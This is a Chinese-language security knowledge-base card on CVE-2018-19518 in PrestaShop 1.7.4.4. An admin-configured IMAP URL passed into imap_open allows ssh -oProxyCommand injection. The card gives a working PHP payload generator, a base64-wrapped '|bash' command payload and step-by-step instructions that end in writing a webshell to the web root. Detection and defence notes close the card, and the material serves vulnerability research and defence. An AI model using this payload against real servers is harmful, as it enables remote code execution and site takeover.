---
id: web-php-rce-prestashop-imap-url-config-imap-open-rce
title: PrestaShop 1.7.4.4 后台客服 IMAP URL 配置拼入 imap_open：留言同步触发 -oProxyCommand 命令执行（CVE-2018-19518）
type: scenario
domain: web
path: web/php/rce
technique: prestashop-admin-imap-url-config-imap-open-rce
tags:
- php
- rce
- prestashop
- imap-open
- cve-2018-19518
- proxycommand
- command-injection
- ssh
- cms
cve:
- CVE-2018-19518
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1359
  verified_at: '2026-12-17T12:19:44+08:00'
  notes: 已对照原文与14张截图核对：PrestaShop 1.7.4.4 AdminCustomerThreadsController::syncImap() 将 PS_SAV_IMAP_URL 拼入 imap_open、payload.php 载荷生成、IMAP URL 表单保存触发、写 /var/www/html/p.php 回显 phpinfo、CVE-2018-19518 引用均一致；原文未给出受影响版本区间（仅实测 1.7.4.4 且称尚无修复版本），未设 affected_versions；未在本库复现。
url: /docs/web/php/rce/web-php-rce-prestashop-imap-url-config-imap-open-rce/
draft: false
kb_aliases:
- PrestaShop IMAP RCE
- PrestaShop imap_open RCE
- PrestaShop 1.7.4.4 RCE
- PS_SAV_IMAP_URL 注入
- AdminCustomerThreads syncImap
---

## 一句话结论

PrestaShop 1.7.4.4 后台「Customer Service → Customer Service Options」里管理员可填的 IMAP URL（配置项 `PS_SAV_IMAP_URL`）会被 `AdminCustomerThreadsController::syncImap()` 原样拼进 `imap_open('{'.$url.':'.$port.$conf_str.'}', $user, $password)`；把 `any -oProxyCommand=echo\t<base64载荷>|base64\td|bash` 填进 IMAP URL 并保存，触发留言同步时 ssh 子进程即执行任意命令，以 Web 进程权限落地 Webshell（CVE-2018-19518 的 PrestaShop 落地）。

## 原理

- 源码位置 `prestashop-1.7.4.4/controllers/admin/AdminCustomerThreadsController.php`：`syncImap()` 先 `Configuration::get('PS_SAV_IMAP_URL')`、`PS_SAV_IMAP_PORT`、`PS_SAV_IMAP_USER`、`PS_SAV_IMAP_PWD`，四项齐全后执行 `$mbox = @imap_open('{'.$url.':'.$port.$conf_str.'}', $user, $password);`——`$url` 完全来自后台配置，未做任何过滤/白名单。
- `imap_open` 底层（UW IMAP c-client）不带 `/norsh` 时会用 rsh/ssh 连接 IMAP 主机；Debian/Ubuntu 上 `/usr/bin/rsh` 指向 ssh，于是 `$url` 被当作 ssh 命令行参数：`url` 写成 `any -oProxyCommand=...` 即注入 ssh 选项，ProxyCommand 在建立连接前由用户 shell 执行，即使连接失败命令也已执行。
- mailbox 串解析不便直接放空格/斜杠：空格改用字面 Tab（`\t`），命令本体 base64 编码后经 `echo <b64>|base64 -d|bash` 还原执行。
- 因为命令是 ssh 子进程执行的，不经过 PHP 内部函数，`disable_functions` 对此无效；利用起点是后台管理员配置项，属于"后台配置注入 → 服务器 RCE"（需要 PrestaShop 后台管理员权限）。
- 原文成文时 PrestaShop 官方尚无修复版本。

## 触发条件

- PrestaShop 1.7.4.4（原文实测版本），PHP 启用 imap 扩展，运行于 Debian/Ubuntu 等 rsh 实为 ssh 的系统。
- 攻击者已登录 PrestaShop 后台（可访问 Customer Service 设置页）。
- `syncImap()` 需要 IMAP URL、port、user、password 四项都非空，故需要在表单里同时填好端口/用户/密码触发同步。

## 利用步骤

1. 生成载荷：`php payload.php "<要执行的命令>"`，输出形如 `any -oProxyCommand=echo\t<base64>|base64\td|bash`。
2. 登录 PrestaShop 1.7.4.4 后台 → Customer Service → Customer Service Options。
3. 把载荷粘贴进 `IMAP URL` 输入框，IMAP port 填 143，IMAP user/password 任意填写后保存。
4. 保存时页面执行 IMAP 同步（`syncImap()`）→ `imap_open('{<载荷>:143...}', ...)` → ssh 执行 ProxyCommand。
5. 页面报 `Cannot connect to the mailbox: No such host as any -oProxyCommand=...` 即说明载荷已进入 imap_open；此时命令已执行。原文用命令写 Webshell 验证：`echo "<?php phpinfo(); ?>" > /var/www/html/p.php`，访问 `http://target/p.php` 显示 phpinfo 即 RCE 成功。

## PoC

载荷生成器 payload.php：

```php
<?php
$payload = $argv[1];
$encoded_payload = base64_encode($payload);
$server = "any -oProxyCommand=echo\t".$encoded_payload."|base64\td|bash";
print("payload: {$server}".PHP_EOL);
```

原文验证命令：

```bash
php payload.php 'echo "<?php phpinfo(); ?>" > /var/www/html/p.php'
# 输出 payload: any -oProxyCommand=echo\t<base64>|base64\td|bash
# 把该串填入后台 IMAP URL 并保存，随后访问 http://target/p.php 看到 phpinfo
```

易错点：`\t` 必须是字面 Tab 字符；直接带空格会使 mailbox 串解析失败。原文以截图展示了后台填写与 `/p.php` phpinfo 回显，未在本库环境复跑。

## 变体与关联

- 底层原语：[[web-php-rce-imap-open-proxycommand-cve-2018-19518]]（`imap_open` mailbox 注入 ssh `-oProxyCommand`，CVE-2018-19518）；本卡是其在 PrestaShop 上的具体入口（后台配置项 → syncImap → imap_open）。
- 变体：同类"后台配置被拼进危险 sink"的其他 CMS 设置项（如 IMAP/SMTP 主机配置、图像处理等）可套用相同思路；若 `syncImap` 的 IMAP URL 来自更低权限的可控输入（越权改配置/CSRF），危害面更大。
- 边界：PrestaShop 该路径需要后台管理员权限；系统 rsh 为真 rsh、无 ssh、`/norsh` 标志、PHP 已修复或禁用 imap_open 时失效。

## 检测与防御

- 检测：后台配置 `PS_SAV_IMAP_URL` 出现 `-oProxyCommand`、`ProxyCommand`、`base64`、`|bash` 等特征；Web 进程派生 ssh/rsh 子进程且带异常 `-o` 选项；Web 根目录出现新建 php 文件（p.php 之类）。
- 防御：升级 PHP/imap 扩展修复 CVE-2018-19518；对 IMAP URL 做格式/白名单校验（只允许主机名/IP+端口）；禁用 imap_open；后台账号强口令 + 二次认证、最小化管理员；限制 PHP 进程权限。
